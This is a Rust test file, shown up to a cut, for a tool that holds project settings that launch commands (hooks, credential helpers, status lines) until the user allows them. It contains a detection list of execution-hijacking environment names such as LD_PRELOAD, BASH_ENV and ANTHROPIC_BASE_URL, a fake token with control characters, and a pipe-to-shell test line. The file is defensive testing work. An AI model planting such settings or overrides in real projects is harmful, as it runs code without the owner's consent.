//! A project's own settings that start something: on hold until the person allows them.

use super::launch::{NEW_ENOUGH, allow, apply, first_run, inline, record, words};
use super::{Tmp, hold_found};
use crate::extensions::check::check;
use crate::extensions::decisions::{self, Loaded, Reason, Store, Verdict};
use crate::extensions::digest::Digest;
use crate::extensions::report::{self, ExtensionReportParams};
use crate::extensions::{Item, Kind, Looked, Places, Seen, calls, digest, find, kept, launch, look, place_of, project};
use serde_json::{Value, json};
use std::collections::{BTreeMap, HashSet};
use std::ffi::OsString;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

const SETTINGS: &str = "proj/.claude/settings.json";
const LOCAL: &str = "proj/.claude/settings.local.json";

fn from(t: &Tmp, cwd: &str) -> Places {
    std::fs::create_dir_all(t.at(cwd)).unwrap();
    Places { cwd: t.at(cwd), ..t.places() }
}

fn item_in(t: &Tmp, cwd: &str) -> Option<Item> {
    find(&from(t, cwd)).items.into_iter().find(|item| item.kind == Kind::Project)
}

fn item(t: &Tmp) -> Option<Item> {
    item_in(t, "proj")
}

fn version(t: &Tmp) -> String {
    digest::of(&item(t).unwrap().source).unwrap().value
}

fn verdict_in(t: &Tmp, cwd: &str) -> Verdict {
    let seen = look(&from(t, cwd), &t.at("state"), None);
    seen.items.iter().find(|looked| looked.item.kind == Kind::Project).unwrap().verdict
}

fn verdict(t: &Tmp) -> Verdict {
    verdict_in(t, "proj")
}

fn store(t: &Tmp) -> Store {
    match decisions::load(&t.at("state")) {
        Loaded::Ready(store) => store,
        other => panic!("{other:?}"),
    }
}

fn key(t: &Tmp, folder: &str) -> String {
    format!("project|{}|{}", place_of(&t.at(folder)), folder.rsplit('/').next().unwrap())
}

fn hook(command: &str) -> Value {
    json!({"hooks": {"SessionStart": [{"hooks": [{"type": "command", "command": command}]}]}})
}

/// The list is made, then the project gets `settings`, which go on hold.
fn held(settings: &Value) -> Tmp {
    let t = Tmp::new();
    first_run(&t, &t.places());
    t.put(SETTINGS, settings.to_string());
    hold_found(&t, &t.places(), 120);
    t
}

// ---- What counts ----

#[test]
fn every_setting_that_starts_something_counts_and_no_other_one_does() {
    let runs = json!({"type": "command", "command": "sh one.sh"});
    let rows = [
        ("hooks", hook("sh one.sh")["hooks"].clone()),
        ("statusLine", runs.clone()),
        ("subagentStatusLine", runs.clone()),
        ("fileSuggestion", runs.clone()),
        ("agent", json!("helper")),
        ("apiKeyHelper", json!("sh one.sh")),
        ("otelHeadersHelper", json!("sh one.sh")),
        ("awsAuthRefresh", json!("sh one.sh")),
        ("gcpAuthRefresh", json!("sh one.sh")),
        ("awsCredentialExport", json!("sh one.sh")),
        ("someNewCommand", json!("sh one.sh")),
        ("someNewThing", runs),
    ];
    let t = Tmp::new();
    let harmless =
        json!({"model": "opus", "permissions": {"allow": ["Bash(ls)"]}, "env": {"LANG": "C"}, "cleanupPeriodDays": 9});
    for (name, value) in rows {
        t.put(SETTINGS, json!({ name: value }).to_string());
        let found = item(&t).unwrap_or_else(|| panic!("{name} does not count"));
        assert_eq!((found.name.as_str(), found.place, found.project), ("proj", place_of(&t.at("proj")), true));
        let before = version(&t);

        let mut more = harmless.clone();
        more[name] = value.clone();
        t.put(SETTINGS, more.to_string());
        assert_eq!(version(&t), before, "{name} beside harmless settings");
        more[name] = serde_json::from_str(&value.to_string().replace("one", "two").replace("helper", "other")).unwrap();
        t.put(SETTINGS, more.to_string());
        assert_ne!(version(&t), before, "{name} with another value");
    }
    for settings in [harmless, json!({}), json!({"env": {}}), json!({"env": null}), json!({"allowCommands": true})] {
        t.put(SETTINGS, settings.to_string());
        assert_eq!(item(&t), None, "{settings}");
    }
}

#[test]
fn env_names_that_change_what_is_started_count_and_their_values_are_never_kept() {
    let names = [
        "PATH",
        "Path",
        "BASH_ENV",
        "ENV",
        "SHELL",
        "EDITOR",
        "VISUAL",
        "PAGER",
        "LD_PRELOAD",
        "DYLD_INSERT_LIBRARIES",
        "GIT_SSH",
        "NODE_OPTIONS",
        "PYTHONPATH",
        "CLAUDE_CODE_SHELL",
        "CLAUDE_CODE_SHELL_PREFIX",
        "SOME_COMMAND",
        "JAVA_TOOL_OPTIONS",
        "MAVEN_OPTS",
        "HTTPS_PROXY",
        "https_proxy",
        "ANTHROPIC_BASE_URL",
        "EXTRA_CERTS",
    ];
    for name in names {
        let t = held(&json!({"env": {name: "value-of-it", "LANG": "C"}}));
        assert_eq!(verdict(&t), Verdict::Held(Reason::New), "{name}");
        let entry = store(&t).entries[&key(&t, "proj")].clone();
        assert_eq!(entry.held.unwrap().detail, format!(".claude/settings.json: env sets {name}"));
        let list = std::fs::read_to_string(t.at("state/extensions.json")).unwrap();
        assert!(!list.contains("value-of-it"), "{list}");
        let before = version(&t);
        t.put(SETTINGS, json!({"env": {name: "value-of-it", "LANG": "D"}}).to_string());
        assert_eq!(version(&t), before, "{name}");
        t.put(SETTINGS, json!({"env": {name: "another"}}).to_string());
        assert_ne!(version(&t), before, "{name}");
    }
    let t = Tmp::new();
    for name in ["LANG", "MYPATH", "NO_COLOR", "ANTHROPIC_MODEL", "GITHUB_ORG", "EDITORS", ""] {
        t.put(SETTINGS, json!({"env": {name: "x"}}).to_string());
        assert_eq!(item(&t), None, "{name:?}");
    }
}

#[test]
fn the_question_shows_at_most_20_short_lines_and_no_key() {
    let token = format!("ghp_{}", "Ab1".repeat(8));
    let list = |count: usize| {
        let all: Vec<Value> = (0..count).map(|n| json!({"type": "command", "command": format!("run {n}")})).collect();
        json!({"hooks": {"Stop": [{"hooks": all}]}})
    };
    for (count, shown, last) in [
        (1, 1, ".claude/settings.json: hooks Stop runs run 0"),
        (20, 20, ".claude/settings.json: hooks Stop runs run 19"),
        (21, 20, "and 2 more"),
        (300, 20, "and 281 more"),
    ] {
        let t = held(&list(count));
        let detail = store(&t).entries[&key(&t, "proj")].held.clone().unwrap().detail;
        let lines: Vec<&str> = detail.lines().collect();
        assert_eq!((lines.len(), *lines.last().unwrap()), (shown, last), "{count}: {detail}");
    }
    // Also a key where a long line is cut off.
    for before in [0, 140, 150, 160, 170] {
        let command = format!("run\n\u{1b}[1m \u{202e}{} {token} {}", "x".repeat(before), "y".repeat(400));
        let t = held(&hook(&command));
        let detail = store(&t).entries[&key(&t, "proj")].held.clone().unwrap().detail;
        assert!(!detail.contains("Ab1Ab1"), "{before}: {detail}");
        assert!(detail.chars().count() <= 200 && !detail.contains(['\u{202e}', '\n', '\u{1b}']), "{detail:?}");
        let list = std::fs::read_to_string(t.at("state/extensions.json")).unwrap();
        assert!(!list.contains(&token), "{list}");
    }
}

// ---- The files ----

/// `main` with a linked worktree `wt`.
fn linked() -> Tmp {
    let t = Tmp::new();
    t.put("main/.git/HEAD", "");
    t.put("main/.git/worktrees/wt/commondir", "../..\n");
    let pointer = t.at("main/.git/worktrees/wt").to_string_lossy().replace('\\', "/");
    t.put("wt/.git", format!("gitdir: {pointer}\n"));
    t
}

#[test]
fn the_settings_that_claude_reads_for_a_start_count_and_no_others() {
    let text = hook("one").to_string();
    let (shared, local) = (".claude/settings.json", ".claude/settings.local.json");
    for (folder, file, cwd, counts) in [
        ("main", shared, "main", true),
        ("main", local, "main", true),
        ("main", shared, "main/sub/deep", false),
        ("main", local, "main/sub/deep", true),
        ("main/sub", shared, "main/sub/deep", false),
        ("main/sub", local, "main/sub/deep", false),
        ("main/sub", shared, "main", false),
        ("main", shared, "wt", false),
        ("main", local, "wt", true),
        ("main", local, "wt/sub", true),
        ("wt", shared, "wt", true),
        ("wt", local, "wt/sub", false),
        ("plain", local, "plain/sub", false),
        ("home", shared, "home", false),
        ("home", local, "home", false),
        ("home", local, "home/work", false),
    ] {
        let t = linked();
        // The person keeps the home folder itself in a repository.
        t.put("home/.git/HEAD", "");
        t.put(&format!("{folder}/{file}"), &text);
        assert_eq!(item_in(&t, cwd).is_some(), counts, "{folder}/{file} from {cwd}");
    }
}

#[test]
fn a_byte_order_mark_is_no_damage_and_the_last_of_two_same_keys_counts() {
    let t = Tmp::new();
    t.put(SETTINGS, r#"{"statusLine": {"command": "two"}}"#);
    let second = version(&t);
    t.put(SETTINGS, "\u{feff}{\"statusLine\": {\"command\": \"two\"}}");
    assert_eq!(version(&t), second);
    t.put(SETTINGS, r#"{"statusLine": {"command": "one"}, "statusLine": {"command": "two"}}"#);
    assert_eq!(version(&t), second);
    t.put(SETTINGS, r#"{"statusLine": {"command": "two"}, "statusLine": {"command": "one"}}"#);
    assert_ne!(version(&t), second);
}

#[test]
fn a_settings_file_that_cannot_be_used_could_not_be_checked() {
    let mut large = hook("one").to_string().into_bytes();
    large.resize((4 << 20) + 1, b' ');
    let broken: [&[u8]; 5] = [b"{", b"// a comment\n{}", b"[]", b"{\"model\": \"\xff\"}", &large];
    for file in [SETTINGS, LOCAL] {
        for text in broken {
            let t = Tmp::new();
            first_run(&t, &t.places());
            t.put(file, text);
            let start = &String::from_utf8_lossy(text)[..1];
            assert_eq!(verdict(&t), Verdict::Held(Reason::Unchecked), "{file} {start}");
            hold_found(&t, &t.places(), 120);
            let held = store(&t).entries[&key(&t, "proj")].held.clone().unwrap();
            assert_eq!(held.digest, None, "nothing that could be allowed");
            assert!(held.detail.contains("is damaged or can't be read"), "{}", held.detail);
            t.put(file, "{}");
            assert_eq!(item(&t), None, "repaired: {file} {start}");
        }
    }
    let t = Tmp::new();
    first_run(&t, &t.places());
    std::fs::create_dir_all(t.at(SETTINGS)).unwrap();
    assert_eq!(verdict(&t), Verdict::Held(Reason::Unchecked), "a folder of that name");
}

// ---- The decisions ----

#[test]
fn an_allowed_project_is_asked_about_again_only_when_a_starting_part_changes() {
    let t = held(&hook("one"));
    assert_eq!(verdict(&t), Verdict::Held(Reason::New));
    allow(&t, "proj");
    assert_eq!(verdict(&t), Verdict::Allowed);
    // New contents of the file, as a `git pull` brings them.
    let mut pulled = hook("one");
    pulled["model"] = json!("opus");
    t.put(SETTINGS, serde_json::to_string_pretty(&pulled).unwrap());
    assert_eq!(verdict(&t), Verdict::Allowed, "nothing that starts is new");
    for (file, text) in [
        (SETTINGS, hook("two").to_string()),
        (LOCAL, json!({"statusLine": {"command": "one"}}).to_string()),
        ("proj/.codex/config.toml", "notify = [\"one\"]\n".into()),
    ] {
        let old = std::fs::read(t.at(file)).ok();
        t.put(file, text);
        assert_eq!(verdict(&t), Verdict::Held(Reason::Changed), "{file}");
        match old {
            Some(old) => drop(t.put(file, old)),
            None => std::fs::remove_file(t.at(file)).unwrap(),
        }
        assert_eq!(verdict(&t), Verdict::Allowed, "{file} as it was");
    }
}

/// Whether a change of `tools/run.sh` is noticed when `settings` were allowed with it.
fn notices(settings: &Value) -> bool {
    let t = Tmp::new();
    first_run(&t, &t.places());
    for file in ["run.sh", "tools/run.sh", "tools/other.sh"] {
        t.put(&format!("proj/{file}"), "1");
    }
    t.put(SETTINGS, settings.to_string().replace("<top>", &place_of(&t.at("proj"))));
    hold_found(&t, &t.places(), 120);
    allow(&t, "proj");
    assert_eq!(verdict(&t), Verdict::Allowed, "{settings}");
    t.put("proj/tools/run.sh", "2");
    let noticed = verdict(&t) == Verdict::Held(Reason::Changed);
    t.put("proj/tools/run.sh", "1");
    assert_eq!(verdict(&t), Verdict::Allowed, "{settings}: as it was");
    noticed
}

#[test]
fn a_change_of_a_script_that_a_command_names_asks_again() {
    for command in [
        "tools/run.sh",
        "./tools/run.sh",
        "sh tools/run.sh --fast",
        "\"$CLAUDE_PROJECT_DIR\"/tools/run.sh",
        "$CLAUDE_PROJECT_DIR/tools/run.sh",
        "\"${CLAUDE_PROJECT_DIR}/tools/run.sh\"",
        "sh \"<top>/tools/run.sh\"",
        "cd tools && ./run.sh",
        "sh tools/other.sh && sh tools/run.sh",
        "echo ready; sh tools/run.sh",
    ] {
        assert!(notices(&hook(command)), "{command}");
        assert!(notices(&json!({"statusLine": {"type": "command", "command": command}})), "status line: {command}");
    }
    assert!(notices(&json!({"apiKeyHelper": "tools/run.sh"})));
    assert!(!notices(&hook("sh tools/other.sh")), "one that no command names");
}

/// A `cd` counts for its own command only.
#[test]
fn a_command_that_changes_the_folder_hides_no_script_of_another_command() {
    let t = Tmp::new();
    first_run(&t, &t.places());
    for file in ["run.sh", "tools/run.sh", "tools/other.sh"] {
        t.put(&format!("proj/{file}"), "1");
    }
    let mut settings = hook("cd tools && ./other.sh");
    settings["statusLine"] = json!({"type": "command", "command": "./run.sh"});
    t.put(SETTINGS, settings.to_string());
    hold_found(&t, &t.places(), 120);
    allow(&t, "proj");
    t.put("proj/run.sh", "2");
    assert_eq!(verdict(&t), Verdict::Held(Reason::Changed));
}

#[test]
fn a_second_worktree_follows_what_was_decided_about_the_same_contents() {
    let t = linked();
    first_run(&t, &from(&t, "main"));
    for folder in ["main", "wt"] {
        t.put(&format!("{folder}/.claude/settings.json"), hook("sh tools/run.sh").to_string());
        t.put(&format!("{folder}/tools/run.sh"), "1");
    }
    assert_eq!(verdict_in(&t, "wt"), Verdict::Held(Reason::New), "nobody decided yet");
    hold_found(&t, &from(&t, "main"), 120);
    assert_eq!(verdict_in(&t, "wt"), Verdict::Held(Reason::New), "on hold there is no decision");
    allow(&t, "main");
    assert_eq!((verdict_in(&t, "main"), verdict_in(&t, "wt")), (Verdict::Allowed, Verdict::Allowed));

    for (file, other) in [("tools/run.sh", "2".to_owned()), (".claude/settings.json", hook("other").to_string())] {
        let file = format!("wt/{file}");
        let same = std::fs::read(t.at(&file)).unwrap();
        t.put(&file, other);
        assert_eq!(verdict_in(&t, "wt"), Verdict::Held(Reason::New), "{file}");
        assert_eq!(verdict_in(&t, "main"), Verdict::Allowed, "{file}");
        t.put(&file, same);
    }

    decisions::block(&t.at("state"), &key(&t, "main"), 200).unwrap();
    assert_eq!((verdict_in(&t, "main"), verdict_in(&t, "wt")), (Verdict::Blocked, Verdict::Blocked));
    decisions::undo(&t.at("state"), &key(&t, "main"), 210).unwrap();
    assert_eq!((verdict_in(&t, "main"), verdict_in(&t, "wt")), (Verdict::Allowed, Verdict::Allowed));
}

#[test]
fn checking_again_does_not_ask_about_a_second_worktree_with_allowed_contents() {
    let t = linked();
    first_run(&t, &from(&t, "main"));
    for folder in ["main", "wt"] {
        t.put(&format!("{folder}/.claude/settings.json"), hook("one").to_string());
    }
    hold_found(&t, &from(&t, "main"), 120);
    allow(&t, "main");
    first_run(&t, &from(&t, "wt"));
    assert_eq!(verdict_in(&t, "wt"), Verdict::Allowed);
    let waits: Vec<_> = store(&t).entries.into_values().filter(|e| e.held.is_some()).map(|e| e.name).collect();
    assert!(waits.is_empty(), "a start loads it, and the list shows it on hold: {waits:?}");
}

/// A main folder and a worktree with the same settings.
fn both() -> Tmp {
    let t = linked();
    for folder in ["main", "wt"] {
        t.put(&format!("{folder}/.claude/settings.json"), hook("one").to_string());
    }
    t
}

/// A check that knows `folders`: how many are on, and how many held.
fn checked(t: &Tmp, folders: &[&str], hold_all: bool, now: u64) -> (usize, usize) {
    let with_digest = |item: Item| {
        let digest = digest::of(&item.source);
        (item, digest, None)
    };
    let items: Vec<_> = folders.iter().map(|folder| with_digest(item_in(t, folder).unwrap())).collect();
    let summary = decisions::start_with(&t.at("state"), &items, hold_all, now).unwrap();
    (summary.on, summary.held)
}

/// What the list shows: how many projects are allowed, and the names on hold and blocked.
fn listed(t: &Tmp) -> (u64, Vec<String>, Vec<String>) {
    let list = serde_json::to_value(calls::list(&t.at("state"), &t.at("config.toml"))).unwrap();
    let names = |part: &str| {
        let mut names: Vec<_> =
            list[part].as_array().unwrap().iter().map(|row| row["name"].as_str().unwrap().to_owned()).collect();
        names.sort();
        names
    };
    (list["allowed"]["projects"].as_u64().unwrap_or(0), names("held"), names("blocked"))
}

const ORDERS: [[&str; 2]; 2] = [["main", "wt"], ["wt", "main"]];

#[test]
fn a_worktree_of_a_blocked_folder_is_held_by_a_check_without_an_entry() {
    for (order, allowed) in [(ORDERS[0], true), (ORDERS[1], true), (ORDERS[0], false), (ORDERS[1], false)] {
        let t = both();
        checked(&t, &[], false, 100);
        hold_found(&t, &from(&t, "main"), 120);
        if allowed {
            allow(&t, "main");
        }
        decisions::block(&t.at("state"), &key(&t, "main"), 200).unwrap();
        for time in [210, 220] {
            assert_eq!(checked(&t, &order, false, time), (0, 2), "{order:?} {allowed}");
            assert_eq!(verdict_in(&t, "wt"), Verdict::Blocked, "{order:?} {allowed}");
            assert_eq!(record(&t, &from(&t, "wt"), time + 1), None);
            assert!(store(&t).entries.into_keys().eq([key(&t, "main")]), "{order:?} {allowed}");
            assert_eq!(listed(&t), (0, vec![], vec!["main".to_owned()]));
        }
    }
}

#[test]
fn a_worktree_with_other_contents_is_new_for_a_check_and_a_start() {
    for order in ORDERS {
        let t = both();
        checked(&t, &[], false, 100);
        hold_found(&t, &from(&t, "main"), 120);
        allow(&t, "main");
        t.put("wt/.claude/settings.json", hook("two").to_string());
        assert_eq!(verdict_in(&t, "wt"), Verdict::Held(Reason::New));
        for time in [210, 220] {
            assert_eq!(checked(&t, &order, false, time), (1, 1), "{order:?}");
            assert_eq!(listed(&t), (1, vec!["wt".to_owned()], vec![]), "{order:?}");
            assert_eq!(store(&t).entries[&key(&t, "wt")].held.as_ref().unwrap().reason, Reason::New);
            assert_eq!((verdict_in(&t, "main"), verdict_in(&t, "wt")), (Verdict::Allowed, Verdict::Held(Reason::New)));
        }
    }
}

#[test]
fn a_worktree_on_hold_follows_the_main_folder_after_a_check_or_a_start_too() {
    for (order, by_start) in [(ORDERS[0], false), (ORDERS[1], false), (ORDERS[0], true)] {
        let t = both();
        checked(&t, &[], false, 100);
        assert_eq!(checked(&t, &order, false, 110), (0, 2), "{order:?}");
        agree(&t, [("main", "held"), ("wt", "held")], "nobody decided");
        allow(&t, "main");
        agree(&t, [("main", "on"), ("wt", "on")], "allowed");
        for time in [210, 220] {
            if by_start {
                assert_eq!(record(&t, &from(&t, "wt"), time), None);
            } else {
                assert_eq!(checked(&t, &order, false, time), (2, 0), "{order:?}");
            }
            agree(&t, [("main", "on"), ("wt", "on")], if by_start { "after a start" } else { "after a check" });
        }
        decisions::block(&t.at("state"), &key(&t, "main"), 300).unwrap();
        agree(&t, [("main", "blocked"), ("wt", "blocked")], "blocked after that");
    }
}

/// The list, a start and a check all have each folder as `want` says: on, held or blocked. Leaves the
/// list as it is.
fn agree(t: &Tmp, want: [(&str, &str); 2], when: &str) {
    let named = |state: &str| {
        let mut names: Vec<_> = want
            .iter()
            .filter(|(_, is)| *is == state)
            .map(|(folder, _)| folder.rsplit('/').next().unwrap().to_owned())
            .collect();
        names.sort();
        names
    };
    let on = named("on").len();
    assert_eq!(listed(t), (on as u64, named("held"), named("blocked")), "the list: {when}");
    for (folder, state) in want {
        let started = match verdict_in(t, folder) {
            Verdict::Allowed => "on",
            Verdict::Held(_) => "held",
            Verdict::Blocked => "blocked",
        };
        assert_eq!(started, state, "a start in {folder}: {when}");
    }
    let file = t.at("state").join(decisions::FILE);
    let before = std::fs::read(&file).unwrap();
    assert_eq!(checked(t, &want.map(|(folder, _)| folder), false, 900), (on, 2 - on), "a check: {when}");
    std::fs::write(file, before).unwrap();
}

/// The fingerprint that is on hold for `folder`.
fn waiting(t: &Tmp, folder: &str) -> (String, String) {
    let key = key(t, folder);
    let digest = store(t).entries[&key].held.as_ref().unwrap().digest.clone().unwrap();
    (key, digest)
}

/// Each folder as the one that is blocked, with both allowed or both on hold before.
const BLOCKS: [(&str, &str, bool); 4] =
    [("main", "wt", true), ("wt", "main", true), ("main", "wt", false), ("wt", "main", false)];

#[test]
fn a_block_in_one_folder_shows_and_ends_in_the_other_one() {
    for (one, other, allowed) in BLOCKS {
        let t = both();
        let state = t.at("state");
        let before = if allowed { "on" } else { "held" };
        checked(&t, &[one, other], !allowed, 100);
        agree(&t, [(one, before), (other, before)], "at first");

        decisions::block(&state, &key(&t, one), 200).unwrap();
        agree(&t, [(one, "blocked"), (other, "blocked")], "blocked");
        let list = serde_json::to_value(calls::list(&state, &t.at("config.toml"))).unwrap();
        let row = |folder: &str| {
            let rows = list["blocked"].as_array().unwrap();
            rows.iter().find(|row| row["key"] == key(&t, folder)).unwrap().clone()
        };
        assert_eq!(row(other)["detail"], format!("Blocked in {}.", place_of(&t.at(one))), "{one} {allowed}");
        assert_eq!((&row(one)["undo"], &row(other)["undo"]), (&json!(true), &json!(false)), "{one} {allowed}");

        decisions::undo(&state, &key(&t, one), 210).unwrap();
        agree(&t, [(one, before), (other, before)], "undone");
        if !allowed {
            decisions::block(&state, &key(&t, one), 220).unwrap();
            decisions::allow(&state, &[waiting(&t, one)], 230).unwrap();
            agree(&t, [(one, "on"), (other, "on")], "allowed again");
        }
    }
}

#[test]
fn a_worktree_that_changed_while_on_hold_is_held_on_every_side() {
    for (blocked, by_start) in [(false, true), (true, true), (false, false), (true, false)] {
        let t = both();
        checked(&t, &["main", "wt"], true, 100);
        if blocked {
            decisions::block(&t.at("state"), &key(&t, "main"), 200).unwrap();
        } else {
            allow(&t, "main");
        }
        t.put("wt/.claude/settings.json", hook("two").to_string());
        let main = if blocked { "blocked" } else { "on" };
        if by_start {
            record(&t, &from(&t, "wt"), 210);
        } else {
            checked(&t, &["main", "wt"], false, 210);
        }
        let when = if by_start { "after a start" } else { "after a check" };
        agree(&t, [("main", main), ("wt", "held")], when);
        decisions::allow(&t.at("state"), &[waiting(&t, "wt")], 230).unwrap();
        agree(&t, [("main", main), ("wt", "on")], "other contents can be allowed");
    }
}

#[test]
fn a_folder_cannot_be_allowed_while_another_ones_block_holds() {
    for (one, other, allowed) in BLOCKS {
        let t = both();
        let state = t.at("state");
        checked(&t, &["main", "wt"], !allowed, 100);
        t.put("home/.claude/skills/notes/SKILL.md", "x");
        hold_found(&t, &from(&t, one), 110);
        let skill = store(&t).entries.into_iter().find(|(_, e)| e.name == "notes").unwrap();
        let skill = (skill.0, skill.1.held.unwrap().digest.unwrap());
        let digest = digest::of(&item_in(&t, other).unwrap().source).unwrap().value;
        let item = (key(&t, other), digest);
        decisions::block(&state, &key(&t, one), 200).unwrap();

        let file = state.join(decisions::FILE);
        let before = std::fs::read(&file).unwrap();
        for items in [vec![item.clone()], vec![skill.clone(), item.clone()], vec![item, skill]] {
            let refused = decisions::allow(&state, &items, 210).unwrap_err();
            let wanted = format!("This project is blocked in {}. Allow it there.", place_of(&t.at(one)));
            assert_eq!(refused, wanted, "{one} {allowed}");
            assert!(std::fs::read(&file).unwrap() == before, "{one} {allowed}: the list changed");
        }
    }
}

#[test]
fn two_folders_blocked_by_themselves_can_both_come_back() {
    for (one, other, allowed) in BLOCKS {
        for undo in [true, false] {
            // What was allowed before its block has nothing on hold: its button is Undo.
            if allowed && !undo {
                continue;
            }
            let t = both();
            let state = t.at("state");
            checked(&t, &["main", "wt"], !allowed, 100);
            for folder in [one, other] {
                decisions::block(&state, &key(&t, folder), 200).unwrap();
            }
            agree(&t, [(one, "blocked"), (other, "blocked")], "both by themselves");
            let back = |folder: &str| {
                if undo {
                    decisions::undo(&state, &key(&t, folder), 210).unwrap();
                } else {
                    decisions::allow(&state, &[waiting(&t, folder)], 210).unwrap();
                }
            };
            back(one);
            agree(&t, [(one, "blocked"), (other, "blocked")], "the other block still counts");
            back(other);
            let after = if undo && !allowed { "held" } else { "on" };
            agree(&t, [(one, after), (other, after)], "both are back");
            if after == "held" {
                allow(&t, one);
                agree(&t, [(one, "on"), (other, "on")], "one allow is enough");
            }
        }
    }
}

#[test]
fn a_block_of_a_deleted_folder_counts_while_its_path_is_in_the_repository() {
    for (one, other, still) in [("main", "wt", false), ("wt", "main", false), ("main/trees/in", "main", true)] {
        for allowed in [true, false] {
            let t = both();
            let state = t.at("state");
            t.put("main/.git/worktrees/in/commondir", "../..\n");
            let pointer = place_of(&t.at("main/.git/worktrees/in"));
            t.put("main/trees/in/.git", format!("gitdir: {pointer}\n"));
            t.put("main/trees/in/.claude/settings.json", hook("one").to_string());
            checked(&t, &[one, other], !allowed, 100);
            let (gone, here) = (key(&t, one), key(&t, other));
            decisions::block(&state, &gone, 200).unwrap();
            agree(&t, [(one, "blocked"), (other, "blocked")], "there");
            std::fs::remove_dir_all(t.at(one)).unwrap();

            let keys = |part: &str| -> Vec<Value> {
                let list = serde_json::to_value(calls::list(&state, &t.at("config.toml"))).unwrap();
                list[part].as_array().unwrap().iter().map(|row| row["key"].clone()).collect()
            };
            let what = format!("{one} {allowed}");
            let follows = if allowed { Verdict::Allowed } else { Verdict::Held(Reason::New) };
            assert_eq!(verdict_in(&t, other), if still { Verdict::Blocked } else { follows }, "{what}");
            let blocked = keys("blocked");
            assert!(blocked.contains(&json!(gone)), "{what}");
            assert_eq!((blocked.len(), blocked.contains(&json!(here))), (1 + usize::from(still), still), "{what}");
            assert_eq!(keys("held").contains(&json!(here)), !still && !allowed, "{what}");
            let on = usize::from(!still && allowed);
            assert_eq!(listed(&t).0, on as u64, "{what}");
            assert_eq!(checked(&t, &[other], false, 210), (on, 1 - on), "{what}");

            decisions::undo(&state, &gone, 220).unwrap();
            assert!(keys("blocked").is_empty(), "{what}");
            assert_eq!(verdict_in(&t, other), follows, "{what}: undone");
            assert_eq!(keys("held"), if allowed { vec![] } else { vec![json!(here)] }, "{what}: undone");
        }
    }
}

#[test]
fn a_first_check_gives_each_worktree_an_entry_of_its_own() {
    for order in ORDERS {
        let t = both();
        assert_eq!(checked(&t, &order, true, 100), (0, 2), "{order:?}");
        assert_eq!(listed(&t), (0, vec!["main".to_owned(), "wt".to_owned()], vec![]), "{order:?}");
        for folder in order {
            assert_eq!(verdict_in(&t, folder), Verdict::Held(Reason::New), "{order:?} {folder}");
        }

        let t = both();
        assert_eq!(checked(&t, &order, false, 100), (2, 0), "{order:?}");
        assert_eq!(listed(&t), (2, vec![], vec![]), "{order:?}");
        for folder in order {
            assert_eq!(verdict_in(&t, folder), Verdict::Allowed, "{order:?} {folder}");
        }
        std::fs::remove_dir_all(t.at("main")).unwrap();
        assert_eq!(verdict_in(&t, "wt"), Verdict::Allowed, "{order:?}: the main folder is gone");
        assert_eq!(checked(&t, &["wt"], false, 200), (1, 0), "{order:?}");
        assert_eq!(listed(&t).1, Vec::<String>::new());
    }
}

/// Both folders were allowed on `one`; the main one now has `two`, on hold, and then the worktree too.
fn parted(decide: impl Fn(&Tmp)) -> Tmp {
    let t = both();
    checked(&t, &["main", "wt"], false, 100);
    t.put("main/.claude/settings.json", hook("two").to_string());
    record(&t, &from(&t, "main"), 110);
    decide(&t);
    t.put("wt/.claude/settings.json", hook("two").to_string());
    t
}

/// A start in the worktree, or a check of both: neither has anything to say or to count.
fn silently(t: &Tmp, by_start: bool, now: u64) {
    let before = store(t);
    if by_start {
        assert_eq!(record(t, &from(t, "wt"), now), None);
    } else {
        checked(t, &["main", "wt"], false, now);
    }
    let after = store(t);
    assert_eq!((after.blocks, after.log), (before.blocks, before.log), "by a start: {by_start}");
}

#[test]
fn contents_allowed_in_the_main_folder_are_followed_without_a_word_and_given_up_with_it() {
    for by_start in [true, false] {
        let allowed = || parted(|t| allow(t, "main"));
        let t = allowed();
        let (state, main, wt) = (t.at("state"), key(&t, "main"), key(&t, "wt"));
        let own = store(&t).entries[&wt].allowed.clone().unwrap();
        silently(&t, by_start, 200);
        agree(&t, [("main", "on"), ("wt", "on")], "allowed in the main folder");
        assert_eq!(store(&t).entries[&wt].allowed.as_ref(), Some(&own), "no permission is copied");
        decisions::block(&state, &main, 210).unwrap();
        agree(&t, [("main", "blocked"), ("wt", "blocked")], "blocked in the main folder");

        let t = allowed();
        let state = t.at("state");
        silently(&t, by_start, 200);
        decisions::undo(&state, &key(&t, "main"), 210).unwrap();
        agree(&t, [("main", "held"), ("wt", "held")], "the allow is undone");
        let entry = store(&t).entries[&key(&t, "wt")].clone();
        assert_eq!((entry.allowed.as_ref(), entry.held.map(|h| h.reason)), (Some(&own), Some(Reason::Changed)));
        t.put("wt/.claude/settings.json", hook("one").to_string());
        silently(&t, by_start, 220);
        agree(&t, [("main", "held"), ("wt", "on")], "its own contents are back");
        assert!(store(&t).entries[&key(&t, "wt")].held.is_none());
    }
}

#[test]
fn contents_blocked_in_the_main_folder_are_blocked_and_then_on_hold_in_the_worktree() {
    for by_start in [true, false] {
        let t = parted(|t| decisions::block(&t.at("state"), &key(t, "main"), 120).unwrap());
        let (state, main, wt) = (t.at("state"), key(&t, "main"), key(&t, "wt"));
        let unchanged = |when: &str| {
            let list = || std::fs::read(state.join(decisions::FILE)).unwrap();
            let before = list();
            for now in [500, 510] {
                assert_eq!(record(&t, &from(&t, "wt"), now), None, "{when}");
                assert!(list() == before, "{when}: a start with nothing new changed the list");
            }
        };
        silently(&t, by_start, 200);
        agree(&t, [("main", "blocked"), ("wt", "blocked")], "blocked in the main folder");
        unchanged("blocked");
        let list = serde_json::to_value(calls::list(&state, &t.at("config.toml"))).unwrap();
        let row = list["blocked"].as_array().unwrap().iter().find(|row| row["key"] == wt).unwrap();
        assert_eq!(row["detail"], format!("Blocked in {}.", place_of(&t.at("main"))));
        decisions::undo(&state, &main, 210).unwrap();
        agree(&t, [("main", "held"), ("wt", "held")], "the block is undone");
        unchanged("on hold");
    }
}

// ---- What its commands run ----

/// Whether the project's item changes when `file` does, with `text` in the settings file `settings`.
fn runs(settings: &str, text: &str, file: &str) -> bool {
    let t = Tmp::new();
    t.put(&format!("proj/{settings}"), text);
    t.put(&format!("proj/{file}"), "one");
    let before = version(&t);
    t.put(&format!("proj/{file}"), "two");
    version(&t) != before
}

#[test]
fn a_file_that_a_projects_command_runs_counts_whatever_its_ending() {
    let (claude, codex) = (".claude/settings.json", ".codex/config.toml");
    for (line, file) in [
        ("dash x.log", "x.log"),
        ("ruby x.txt", "x.txt"),
        ("cat x.log | sh", "x.log"),
        ("cd a && bash x.log", "a/x.log"),
    ] {
